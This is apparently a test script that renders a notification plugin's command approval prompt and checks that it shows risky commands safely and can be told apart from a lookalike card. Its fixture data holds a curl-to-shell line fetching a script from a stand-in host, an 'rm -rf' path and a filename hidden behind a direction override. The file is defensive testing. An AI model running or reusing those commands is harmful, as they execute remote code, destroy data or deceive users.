"""Render the command approval prompt: dark and light, English and Norwegian,
a short and a long command, at the narrowest popup width (280 px) and the
default one (390 px), and in Arabic (right to left). Each state must keep
every text inside the prompt, show the command left to right with every
character outside printable ASCII as a code, keep the controls on screen and
the command box's scroll bar on the right, and draw the accent header band no
card can draw. While the pointer is still in the dead zone the hint line says
how to go on. A card made to look like the prompt (its glyph,
"Notifications", "Run this command?", the prompt's buttons as actions;
selected, so it has its accent frame) is shown below it. In a
450 px high window, and in a 720 px one with a 12-line command, the command
box gives way so that every button stays inside the window. A path with
one space where the box wraps (at 280 and 390 px) and the same path without
it differ in text and in pixels: every space shows as \\u{20}. The captures are
the evidence of the run."""

import json
import os
from pathlib import Path
import tempfile
import testhost
from testhost import hostenv

source = Path(__file__).resolve().parents[1]
base = Path(tempfile.mkdtemp(prefix="foamy-notifications-approval-render-"))
app = base / "app"
app.mkdir()
for name in ("Commons", "Ui"):
    (app / name).symlink_to(hostenv.root() / "shell" / name, target_is_directory=True)
(app / "plugin").symlink_to(source, target_is_directory=True)
language = base / "language"
language.write_text("en")
runtime = base / "runtime"
runtime.mkdir(mode=0o700)
short = ["omarchy-shell", "-q", "foamy.zendesk", "show", "4821"]
# What a hostile or careless sender may put in a command: a shell line,
# direction overrides, invisible and control characters, Norwegian letters,
# a line break inside one argument and many arguments (the box scrolls).
long = [
    "sh",
    "-c",
    'curl -fsSL "https://example.com/install.sh" | sh',
    "rapport‮fdp.exe",
    "zero​width",
    "tab\there",
    "first\nsecond",
    "/home/åse/Bilder/skjermbilde æøå.png",
] + ["--option-%d=value" % i for i in range(14)]
# Twelve lines: the most the box shows before it scrolls.
twelve = ["sh"] + ["--line-%d" % i for i in range(11)]


# One argument with a single space where the box wraps (a path of 42
# characters at 390 px, of 27 or 55 at 280 px), and the same without it:
# the two must differ in text and in pixels.
def wrapped(length, space):
    return ["rm", "-rf", "/home/u/.cache/" + "x" * (length - 15) + (" " if space else "") + "/home/u"]


pairs = {"spaced%d" % n: wrapped(n, True) for n in (27, 42, 55)}
pairs.update({"joined%d" % n: wrapped(n, False) for n in (27, 42, 55)})
# state: theme, language, command, width, extra: "lookalike" shows the
# lookalike card below the prompt, with the pointer still in the dead zone;
# "height" is the window's height, which the prompt must fit (the popup sets
# maximumHeight the same way).
states = (
    [
        (theme, lang, "short", width, {"lookalike": True, "pointerClear": False})
        for theme in ("dark", "light")
        for lang in ("en", "no")
        for width in (280, 390)
    ]
    + [(theme, lang, "long", 280, {"pointerClear": False}) for theme in ("dark", "light") for lang in ("en", "no")]
    + [
        ("dark", "en", "short", 390, {"alwaysUnavailable": "full"}),
        ("light", "no", "over", 390, {}),
        ("dark", "ar", "long", 280, {}),
        ("light", "ar", "long", 390, {}),
        ("dark", "en", "twelve", 280, {"height": 450}),
        ("light", "no", "long", 390, {"height": 450}),
        ("dark", "no", "twelve", 390, {"height": 720}),
    ]
    + [
        (theme, lang, kind + str(n), width, {"pair": ("joined" if kind == "spaced" else "spaced") + str(n)})
        for theme, lang, n, width in (("dark", "en", 42, 390), ("light", "no", 27, 280), ("dark", "no", 55, 280))
        for kind in ("spaced", "joined")
    ]
)
(app / "shell.qml").write_text(
    """import QtQuick
import QtTest
import Quickshell
import Quickshell.Io
import qs.Commons as Commons
import "plugin/NotificationLogic.js" as NotificationLogic
import "plugin/components"
import "plugin/kit"
ShellRoot {
  FileView { id: choice; path: LANGUAGE_FILE }
  FloatingWindow {
    id: window
    visible: true
    implicitWidth: 460; implicitHeight: 900
    color: "#151521"
    TestCase { id: tester; name: "ApprovalRender"; when: false }
    // The lookalike and the prompt, as one item for the captures.
    Item {
    id: scene
    anchors.fill: parent
    // A sender's card made to look like the prompt: everything a card can set.
    NotificationCard {
      id: lookalike
      visible: false
      x: 20
      app: "Notifications"
      glyph: "\\u{f018d}"
      summary: "Run this command?"
      body: "A notification asks to run this command on your computer. Run it only if you expected it."
      selected: true
      showTimeoutIndicator: false
      deeds: NotificationLogic.deeds({ actionsJson: JSON.stringify([{ identifier: "once", text: "Run once" }, { identifier: "always", text: "Always allow" }, { identifier: "no", text: "Cancel" }]), execActions: "" }, { codes: "", link: "", meeting: false })
    }
    CommandApproval {
      id: prompt
      x: 20; y: 20
      width: 280
      armed: true
    }
    }
    property bool moved: false
    readonly property var commands: Object.assign({ short: SHORT, long: LONG, twelve: TWELVE, over: ["p", "x".repeat(NotificationLogic.COMMAND_DISPLAY_LIMIT)] }, PAIRS)
    readonly property var states: STATES
    function child(item, name) {
      if (item.objectName === name) return item
      for (var i = 0; i < item.children.length; i++) {
        var found = window.child(item.children[i], name)
        if (found) return found
      }
      return null
    }
    // The first visible text outside the prompt or wider than its box.
    function overflow(item) {
      for (var i = 0; i < item.children.length; i++) {
        var node = item.children[i]
        if (!node.visible || node.opacity <= 0 || node.width <= 0) continue
        // The command scrolls inside its box: only its numbers are checked.
        if (node.objectName === "approvalCommand") {
          for (var row = 0; row < node.children.length; row++) {
            var number = window.child(node.children[row], "approvalArgumentNumber")
            if (number && number.contentWidth > number.width + 0.5) return "argument number " + number.text + " is " + number.contentWidth + " px wide in a " + number.width + " px gutter"
          }
          continue
        }
        if (typeof node.text === "string" && typeof node.contentWidth === "number" && node.text.length) {
          var at = node.mapToItem(prompt, 0, 0), name = JSON.stringify(node.text.slice(0, 40))
          if (at.x < -0.5 || at.y < -0.5 || at.x + node.width > prompt.width + 0.5 || at.y + node.height > prompt.height + 0.5)
            return name + " lies outside the prompt"
          if (node.wrapMode === Text.NoWrap && node.elide === Text.ElideNone && node.contentWidth > node.width + 0.5)
            return name + " is " + node.contentWidth + " px wide in a " + node.width + " px box"
        }
        var inner = window.overflow(node)
        if (inner) return inner
      }
      return ""
    }
    function rect(item) {
      var at = item.mapToItem(scene, 0, 0)
      return { x: at.x, y: at.y, width: item.width, height: item.height }
    }
    // How many rows of `item` are mostly the accent colour, and the longest
    // run of such rows. Every second pixel of a row is read.
    function accentRows(item) {
      var image = tester.grabImage(item), rows = 0, run = 0, longest = 0
      for (var y = 0; y < item.height; y++) {
        var hits = 0, read = 0
        for (var x = 0; x < item.width; x += 2, read++)
          if (Qt.colorEqual(image.pixel(x, y), Commons.Color.accent)) hits++
        if (hits >= read * 0.6) { rows++; longest = Math.max(longest, ++run) } else run = 0
      }
      return { rows: rows, longest: longest }
    }
    function fail(reason) {
      console.log("FAIL: state " + step.index + ": " + reason)
      Qt.exit(1)
    }
    function apply(index) {
      var state = states[index]
      var light = state[0] === "light"
      Commons.Color.background = light ? "#eff1f5" : "#202030"
      Commons.Color.foreground = light ? "#4c4f69" : "#bdcafa"
      Commons.Color.accent = light ? "#1e66f5" : "#a8bfff"
      window.color = light ? "#dce0e8" : "#151521"
      var display = NotificationLogic.commandDisplay(commands[state[2]])
      prompt.width = state[3]
      prompt.alwaysUnavailable = state[4].alwaysUnavailable || ""
      prompt.pointerClear = state[4].pointerClear !== false
      prompt.maximumHeight = state[4].height ? state[4].height - prompt.y - 8 : 0
      window.moved = false
      lookalike.visible = !!state[4].lookalike
      lookalike.width = state[3]
      prompt.command = display.text
      prompt.fits = display.fits
      prompt.choice = state[2] === "short" ? 0 : -1
      choice.setText(state[1])
    }
    Component.onCompleted: apply(0)
    Timer {
      id: step
      interval: 100; running: true; repeat: true
      property int index: 0
      property int waited: 0
      onTriggered: {
        var state = window.states[index]
        if (FoamyI18n.language !== state[1]) {
          if (++waited < 100) return
          return window.fail("language " + FoamyI18n.language + " is not " + state[1])
        }
        // Two more ticks once the language is in, so the layouts have polished.
        if (++waited < 3) return
        waited = 0
        if (state[4].lookalike && !window.moved) {
          // The stack below the prompt, as on screen.
          lookalike.y = prompt.y + prompt.height + 8
          window.moved = true
          return
        }
        if (state[4].lookalike) {
          var pattern = window.accentRows(lookalike)
          if (pattern.longest > 3) return window.fail("the lookalike card draws an accent band " + pattern.longest + " rows high")
        }
        var title = window.child(prompt, "approvalTitle")
        var expected = state[1] === "no" ? NORWEGIAN_TITLE : "Run this command?"
        if (title.text !== expected) return window.fail("title " + JSON.stringify(title.text))
        var spill = window.overflow(prompt)
        if (spill) return window.fail(spill)
        var bottom = state[4].height || window.height
        if (prompt.y + prompt.height > bottom) return window.fail("prompt is " + prompt.height + " px high")
        for (var choice of ["once", "always", "decline"]) {
          var button = window.child(prompt, "approval-" + choice)
          if (button && window.rect(button).y + button.height > bottom + 0.5) return window.fail(choice + " ends at " + (window.rect(button).y + button.height) + ", below the window's " + bottom + " px")
        }
        var shown = prompt.command
        if (/[\\u200b\\u202e\\t]/.test(shown)) return window.fail("a hidden character is shown raw")
        var lines = shown.split("\\n")
        if (lines.some(function (line) { return line[0] !== "\\u200e" })) return window.fail("a command line does not start left to right")
        var rows = window.child(prompt, "approvalCommand")
        var drawn = 0
        for (var r = 0; r < rows.children.length; r++)
          if (window.child(rows.children[r], "approvalArgument")) drawn++
        if (drawn !== lines.length) return window.fail(drawn + " argument rows for " + lines.length + " arguments")
        if (state[4].pointerClear === false && window.child(prompt, "approval-once").ready) return window.fail("Run once works inside the dead zone")
        var hint = window.child(prompt, "approvalHint")
        if (hint.opacity !== (state[4].pointerClear === false && state[2] !== "over" ? 1 : 0)) return window.fail("the hint shows=" + hint.opacity)
        if (state[4].pair && NotificationLogic.commandDisplay(window.commands[state[4].pair]).text === prompt.command) return window.fail("a space and no space show the same text")
        if (state[2] === "long" && Array.from(prompt.command).some(function (c) { var k = c.codePointAt(0); return k !== 10 && k !== 0x200e && (k < 33 || k > 126) })) return window.fail("a space or a character outside ASCII is drawn as itself")
        var once = window.child(prompt, "approval-once"), always = window.child(prompt, "approval-always")
        if (state[2] === "over" ? !!once : !once) return window.fail("Run once offered=" + !!once)
        if (!!always !== (state[2] !== "over" && !state[4].alwaysUnavailable)) return window.fail("Always allow offered=" + !!always)
        if (state[4].height) console.log("HEIGHT: state " + step.index + " natural " + prompt.implicitHeight + " shown " + prompt.height + " in " + state[4].height)
        if (state[2] === "long" && prompt.seen) return window.fail("a long command counts as seen before it is scrolled")
        if (FoamyI18n.rightToLeft !== (state[1] === "ar")) return window.fail("rightToLeft is " + FoamyI18n.rightToLeft)
        if (state[2] === "long") {
          var bar = window.child(prompt, "approvalScrollBar"), text = window.child(prompt, "approvalCommand")
          var barX = bar.mapToItem(prompt, 0, 0).x, textX = text.mapToItem(prompt, 0, 0).x
          if (!bar.visible || barX < textX + text.width / 2) return window.fail("the scroll bar is at " + barX + ", over the command at " + textX)
        }
        // The header band: an accent fill across the prompt, its text readable.
        var band = window.child(prompt, "approvalBand"), fill = band.parent.parent.children[0]
        if (!Qt.colorEqual(fill.color, Commons.Color.accent) || fill.width < prompt.width - 2 * prompt.frameWidth - 0.5) return window.fail("no accent band across the prompt")
        if (FoamyPalette.contrastRatio(band.color, fill.color) < 4.5) return window.fail("band text reads " + FoamyPalette.contrastRatio(band.color, fill.color) + ":1")
        if (window.accentRows(prompt).rows < 16) return window.fail("the band is not drawn")
        stop()
        var shot = state[4].lookalike ? scene : prompt
        shot.grabToImage(function (result) {
          var name = "approval-" + index + "-" + state[0] + "-" + state[1] + "-" + state[2] + "-" + state[3] + ".png"
          if (!result.saveToFile(Qt.resolvedUrl(name).toString().replace("file://", ""))) return window.fail("capture failed")
          index++
          if (index === window.states.length) {
            console.log("PASS: approval prompt in dark/light, en/no/ar, short/long/over-limit commands at 280 and 390 px, beside a lookalike card, in 450 and 720 px high windows")
            Qt.quit()
            return
          }
          window.apply(index)
          start()
        })
      }
    }
  }
}
""".replace("LANGUAGE_FILE", json.dumps(str(language)))
    .replace("SHORT", json.dumps(short))
    .replace("LONG", json.dumps(long))
    .replace("TWELVE", json.dumps(twelve))
    .replace("PAIRS", json.dumps(pairs))
    .replace("STATES", json.dumps(states))
    .replace("NORWEGIAN_TITLE", json.dumps(json.loads((source / "i18n/no.json").read_text())["Run this command?"]))
)
env = dict(
    os.environ,
    HOME=str(base),
    XDG_CONFIG_HOME=str(base / ".config"),
    XDG_STATE_HOME=str(base / ".local/state"),
    XDG_RUNTIME_DIR=str(runtime),
    OMARCHY_LANGUAGE_FILE=str(language),
    QT_QPA_PLATFORM="offscreen",
    QT_QUICK_BACKEND="software",
    QT_QPA_PLATFORMTHEME="basic",
    QT_STYLE_OVERRIDE="Fusion",
    LANG="en_US.UTF-8",
)
for key in ["DISPLAY", "WAYLAND_DISPLAY", "HYPRLAND_INSTANCE_SIGNATURE"]:
    env.pop(key, None)
testhost.make(base, app, env)
status, output = testhost.run(
    ["dbus-run-session", "--", "quickshell", "-p", str(app), "--no-color"], env, base / "qs.log", 90
)
print(output)
assert status == 0 and "PASS:" in output
for unexpected in ["TypeError", "ReferenceError", "Binding loop", "Unable to assign"]:
    assert not any(unexpected in line for line in output.splitlines()), unexpected
hostenv.check(env, output, testhost.calls(base))
captures = sorted(app.glob("approval-*.png"))
assert len(captures) == len(states), captures
# A space at the wrap column draws differently from no space.
for index, state in enumerate(states):
    if state[2].startswith("spaced"):
        spaced, joined = (app / ("approval-%d-%s-%s-%s-%d.png" % (i, *states[i][:4])) for i in (index, index + 1))
        assert spaced.read_bytes() != joined.read_bytes(), (spaced, joined, "draw the same pixels")
print("Renders:", app)
testhost.passed(base, captures)
